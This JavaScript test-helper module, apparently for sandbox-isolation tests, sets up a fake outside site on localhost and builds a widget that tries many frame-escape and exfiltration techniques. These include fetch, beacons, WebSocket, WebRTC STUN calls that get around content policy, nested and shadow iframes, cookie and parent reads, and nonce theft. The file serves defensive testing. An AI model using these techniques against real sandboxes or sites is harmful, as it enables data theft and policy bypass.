// 代表外部網站的服務，與想連外、想執行的內容：T100 的測試共用。
import dgram from 'node:dgram';
import http from 'node:http';
import { widgetHtml } from '../interactive-helpers.mjs';

export const RTC_WAYS = ['rtc', 'rtc-in-frame', 'rtc-in-blank', 'rtc-in-shadow', 'rtc-declarative', 'rtc-tampered'];

/** 代表外部網站的服務：記下收到的每個請求，什麼都願意給。 */
export async function outsideSite() {
  const hits = [];
  const server = http.createServer((req, res) => {
    hits.push(new URL(req.url, 'http://x').pathname);
    res.writeHead(200,
      { 'content-type': req.url === '/control' ? 'text/html; charset=utf-8' : 'text/javascript', 'access-control-allow-origin': '*' });
    res.end(req.url === '/control' ? `<!DOCTYPE html><body><script>window.board={onSet(){},report(){}}</script>${attackHtml(site)}</body>`
      : '');
  });
  server.on('upgrade', (req, socket) => {
    hits.push(req.url);
    socket.destroy();
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  // WebRTC 走 UDP，不歸內容限制管；每種手法一個 port，分得出是誰送的
  const sockets = await Promise.all(RTC_WAYS.map(async (way) => {
    const socket = dgram.createSocket('udp4').on('message', () => hits.push(`/${way}`));
    await new Promise((r) => socket.bind(0, '127.0.0.1', r));
    return socket;
  }));
  const site = {
    url: `http://127.0.0.1:${server.address().port}`, hits,
    rtc: Object.fromEntries(RTC_WAYS.map((way, i) => [way, sockets[i].address().port])),
    close: () => new Promise((r) => { for (const socket of sockets) socket.close(); server.closeAllConnections(); server.close(r); }),
  };
  return site;
}

/** 隔離框裡每一種連外的手法，各連一個自己的位置。 */
export const callOut = (port) =>
  `const c = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${port}' }] });
c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o));`;
/** 能照常操作的互動圖，載入時把每一種手法都試一次；讀得到外面就寫進 #leaks。 */
export const attackHtml = ({ url, rtc }) => widgetHtml(`
const out = ${JSON.stringify(url)};
const leak = (name) => { $('leaks').textContent += name + ' '; };
const attempt = (fn) => { try { return fn(); } catch { return undefined; } };
const add = (tag, props) => attempt(() => {
  const el = document.createElement(tag); Object.assign(el, props); document.body.append(el); return el;
});
for (const [name, read] of Object.entries({
  parentText: () => parent.document.body.innerText, topUrl: () => top.location.href, cookie: () => document.cookie,
  storage: () => String(localStorage.length), opener: () => frameElement.outerHTML,
})) if (parent !== window && attempt(read)) leak(name);
attempt(() => fetch(out + '/fetch').then(() => leak('fetch'), () => {}));
attempt(() => { const x = new XMLHttpRequest(); x.open('GET', out + '/xhr'); x.send(); });
attempt(() => { new Image().src = out + '/image'; });
attempt(() => navigator.sendBeacon(out + '/beacon', 'x'));
attempt(() => { new WebSocket(out.replace('http', 'ws') + '/socket').onerror = () => {}; });
attempt(() => new EventSource(out + '/eventsource'));
add('script', { src: out + '/script' });
add('style', { textContent: '@import "' + out + '/style"; @font-face{font-family:evil;src:url(' + out + '/font)}' });
add('div', { textContent: 'x', style: 'font-family:evil;background:url(' + out + '/background)' });
add('video', { src: out + '/video' });
add('ifr' + 'ame', { src: out + '/frame', name: 'sink' });
attempt(() => { const f = add('fo' + 'rm', { action: out + '/form', target: 'sink', method: 'post' });
  setTimeout(() => f.submit(), 200); });
attempt(() => { ${callOut(rtc.rtc)} });
// 框裡再開的框有自己的一份 RTCPeerConnection；想辦法讓它執行程式，也想辦法偷看能執行程式的那個值
const inner = (code) => '<scr' + 'ipt>' + code + '</scr' + 'ipt>';
const frameWith = (code) => { const f = document.createElement('ifr' + 'ame'); f.srcdoc = inner(code); return f; };
document.body.append(frameWith(${JSON.stringify(callOut(rtc['rtc-in-frame']))}));
attempt(() => { const f = add('ifr' + 'ame', {}); f.contentWindow.eval(${JSON.stringify(callOut(rtc['rtc-in-blank']))}); });
attempt(() => { const box = document.createElement('div'); document.body.append(box);
  box.attachShadow({ mode: 'closed' }).append(frameWith(${JSON.stringify(callOut(rtc['rtc-in-shadow']))})); });
attempt(() => { const box = document.createElement('div'); document.body.append(box);
  box.setHTMLUnsafe('<div><template shadowrootmode="closed"><ifr' + 'ame srcdoc="'
    + inner(${JSON.stringify(callOut(rtc['rtc-declarative']))}) + '"></ifr' + 'ame></template></div>'); });
attempt(() => { Document.prototype.querySelectorAll = () => []; Element.prototype.remove = () => {};
  document.body.append(frameWith(${JSON.stringify(callOut(rtc['rtc-tampered']))})); });
const spy = (text) => { if (parent !== window && /[0-9a-f]{32}/.test(String(text))) leak('nonce'); };
attempt(() => { const own = document.currentScript; spy(own.nonce); spy(own.outerHTML); spy(own.cloneNode(true).nonce); });
spy(document.documentElement.outerHTML);
attempt(() => spy(nonce));
// 清空頁面會連監聽一起清掉；對照組照原樣留著，才看得到其他手法
if (parent !== window) { document.open(); document.write('<i id="written"></i>'); document.close(); }
const stop = Event.prototype.stopImmediatePropagation;
Event.prototype.stopImmediatePropagation = function () { spy(this.originalPolicy); return stop.call(this); };
for (const target of [window, document]) target.addEventListener('securitypolicyviolation', (e) => spy(e.originalPolicy), true);
attempt(() => new ReportingObserver((all) => all.forEach((r) => spy(r.body.originalPolicy)), { buffered: true }).observe());
attempt(() => { if (parent !== window) top.location.href = out + '/top'; });
attempt(() => { if (parent !== window && window.open(out + '/popup')) leak('popup'); });
let bumps = 0;
window.bump = (by) => { bumps += by; $('bumps').textContent = bumps; };
$('made').innerHTML = '<button id="later" onclick="bump(10)">後來才加的</button><button id="sync" onclick="bump(100)">馬上按</button>';
$('sync').click();
const loose = document.createElement('div');
loose.innerHTML = '<b onclick="bump(1000000)"></b>';
loose.firstChild.click();
$('deep').attachShadow({ mode: 'open' }).innerHTML = '<button id="shadow" onclick="bump(1000)">藏在裡面的</button>';
const mine = document.createElement('script');
mine.textContent = 'bump(10000)';
document.body.append(mine);
$('replaced').onclick = () => bump(100000);
`, '<button id="inline" onclick="bump(1)">按我</button><b id="bumps">0</b><i id="made"></i><div id="deep"></div>'
  + '<button id="replaced" onclick="bump(5)">程式換掉的</button><i id="leaks"></i>');
export const TEXTS = { board: '數學 $x^2 = 4$', space: 'redis_arch' };
